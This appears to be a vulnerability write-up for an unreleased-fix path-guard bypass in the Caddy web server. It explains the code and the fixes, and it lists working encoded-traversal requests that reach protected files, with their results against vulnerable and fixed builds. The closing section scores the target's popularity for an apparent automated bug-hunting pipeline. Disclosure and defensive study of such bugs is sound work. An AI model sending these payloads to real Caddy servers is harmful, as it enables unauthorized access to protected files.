# CaddyPicklock — escaped-path matcher guard bypass in Caddy v2.11.9 (0-day)

| | |
|---|---|
| Product + version | **Caddy** v2.11.9 (latest release) — `github.com/caddyserver/caddy`, tag v2.11.9 dereferences to commit `0d98caea58f794f88e709b1bef2880996a471bca` |
| CVSS | **7.5 High** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| CWE | **CWE-22** (Path Traversal) / **CWE-436** (Interpretation Conflict) / **CWE-863** (Incorrect Authorization) |

**Fixes (both unreleased):**
- `924072a1ead8ad6843e0b45299dccf6b72f18f12` — *"caddyhttp: resolve escaped dot segments and slashes in path matcher (#8547)"* (2026-12-24T11:05:57Z)
- `1971eb8bcab1cf2f4a5ef0283ce4e39efdbf759e` — *"caddyhttp: fix escaped path matcher edge cases (#8584)"* (2026-12-24T12:36:52Z)

The latest public release tag **v2.11.9** predates both commits, so v2.11.9 is still
vulnerable. No public CVE/GHSA exists as of 2026-12-27.

## The bug

Caddy's `path` matcher is commonly used as a guard in front of handlers
(`@denied path ...` + `respond 403`, or route gating before `file_server` /
`reverse_proxy`). When a matcher pattern contains a percent sign, Caddy enters a
special branch that compares the pattern only against the **raw escaped request
path** (`r.URL.EscapedPath()`):

```go
// vulnerable: modules/caddyhttp/matchers.go @ 0d98caea (v2.11.9), lines 479-492
if strings.Contains(matchPattern, "%") {
    escapedPath := r.URL.EscapedPath()
    ...
    reqPathForPattern := CleanPath(escapedPath, mergeSlashes) // leaves %2e%2e / %2f intact
    if m.matchPatternWithEscapeSequence(reqPathForPattern, matchPattern) {
        return true, nil
    }
    // no fallback to the decoded r.URL.Path
    continue
}
```

Handlers such as `file_server` act on the **decoded** `r.URL.Path` instead:

```go
// modules/caddyhttp/fileserver/staticfiles.go:303
filename := strings.TrimSuffix(caddyhttp.SanitizedPathJoin(root, r.URL.Path), "/")
// modules/caddyhttp/caddyhttp.go:257
relPath := path.Clean("/" + reqPath)[1:]
```

Because the matcher inspects the unresolved escaped spelling while the handler
resolves `%2e%2e` (dot segments), `%2f` (slashes), and `%2F` (leading slash) into
the protected path, an unauthenticated client can reach a guarded file without
the guard ever matching:

* Request `/x/%2e%2e/uploads/shell.php`: the escaped path does not match
  `/uploads/%*`, so the `@denied` guard does not fire; `file_server` decodes it
  to `/x/../uploads/shell.php`, `SanitizedPathJoin` cleans it to
  `/uploads/shell.php`, and serves the protected file.
* The same disagreement affects patterns with escaped characters such as
  `/adm%20panel/*`: `/x/%2e%2e/adm%20panel/tool.php` bypasses the guard.
* A trailing `%*` pattern also failed to behave as a prefix match in the old
  matcher (e.g. `/uploads/shell.php/x` matching `/uploads/%*` downstream);
  commit `1971eb8` fixes that too.

The fix (`modules/caddyhttp/matchers.go:492-500, 563-618`) resolves escaped dot
segments and escaped slashes before matching (`resolveEscapedPath`) and treats a
trailing `%*` prefix as a prefix match, so the matcher judges the same
normalized path that handlers act on.

## The exploit (real end-to-end)

A realistic Caddyfile guard configuration:

```
http://127.0.0.1:PORT {
    root * /srv/www
    @denied path /uploads/%* /adm%20panel/*
    respond @denied "Forbidden" 403
    file_server
}
```

The PoC runs the **real** `cmd/caddy` binary built from source at vulnerable
v2.11.9 and at fixed commit `1971eb8bcab1`, starts both as real HTTP servers,
and sends the exploit + control requests:

| request | vulnerable v2.11.9 | fixed 1971eb8b |
|---|---|---|
| `GET /uploads/shell.php` (direct guard) | **403** | 403 |
| `GET /ok/page.php` (public control) | 200 | 200 |
| `GET /x/%2e%2e/uploads/shell.php` | **200 + SECRET-FLAG** | 403 |
| `GET /dirindex/x%2f..%2f..%2fuploads%2fshell.php` | **200 + SECRET-FLAG** | 403 |
| `GET /%2Fuploads/shell.php` | **200 + SECRET-FLAG** | 403 |
| `GET /x/%2e%2e/adm%20panel/tool.php` | **200 + SECRET-TOOL** | 403 |

## Run it

```
bash run.sh
```

`run.sh` uses the cached real Caddy binaries under
`/home/millie/tmp/caddyescape` (built by `build.sh` on first use; the fixed
binary requires Go 1.26, cached locally). `exploit.py` stages the files, starts
both real Caddy servers, drives the requests, and prints
`RESULT: CaddyPicklock EXPLOITED` on success.

## Threat model / scope

* **Precondition:** a path-based guard whose matcher pattern contains a percent
  escape — for example the documented escaped-wildcard form `/uploads/%*`, or a
  pattern with escaped characters such as `/adm%20panel/*` — placed before
  `file_server` (or another handler). Pattern guards without `%` are not
  affected by this branch.
* **Impact:** unauthenticated bypass of the path guard, serving protected files
  inside the configured `root` (or reaching the guarded downstream handler).
  `SanitizedPathJoin` still confines access to the served root, so this is not an
  arbitrary filesystem escape.
* **Unauthenticated, remote, deterministic:** a single crafted GET, no special
  privileges or user interaction.
* **Prominence:** Caddy is a widely deployed Go web server (`caddyserver/caddy`).

## Prominence gate

`python3 drawing_board/prominence.py --wildcard caddyserver/caddy` was attempted on
2026-12-27 and exited 2 (`VERDICT: UNKNOWN — no GitHub stats and no npm downloads could
be fetched`; `[warn] GitHub fetch failed for caddyserver/caddy: HTTP Error 403: rate
limit exceeded`, unauth GitHub API quota exhausted, reset 2026-12-27T12:00:30Z). Per
`prompts/wildcard_hunter.md`, the same criteria were triaged manually using the public
GitHub repository page and shields.io/ungh.cc metadata (not the rate-limited API):

* language: Go (98.6% Go); not a fork (`isFork: false`), not archived
  (`isArchived: false`), not a template (`isTemplate: false`);
* stars: 80,508; forks: 5,485; last push: 2026-12-24T13:40:14Z (active);
* anti-cheat scan: description *"Fast and extensible multi-platform HTTP/1-2-3 web
  server with automatic HTTPS"*, topics web-server/go/http/https/reverse-proxy — no
  curriculum/educational/demo/"not an official product" markers;
* score with the gate's formula: `min(60, 12*log10(80508+1)) = 58.9` +
  `min(20, 6.6*log10(5485+1)) = 20.0`, recency multiplier 1.0 → **78.9 ≥ 70** (hard
  floor 1000 stars met); prior `prominence.py --wildcard caddyserver/caddy` PASS on
  2026-11-12 (CaddyWormhole) scored 78.8 at 79k★, same repo/language.

## Independent fixes / references

* `924072a1ead8ad6843e0b45299dccf6b72f18f12` (PR #8547)
* `1971eb8bcab1cf2f4a5ef0283ce4e39efdbf759e` (PR #8584)
* Upstream regression tests: `caddytest/integration/escapedpath_test.go`
  (introduced by 924072a) exercise the exact guard-bypass requests.
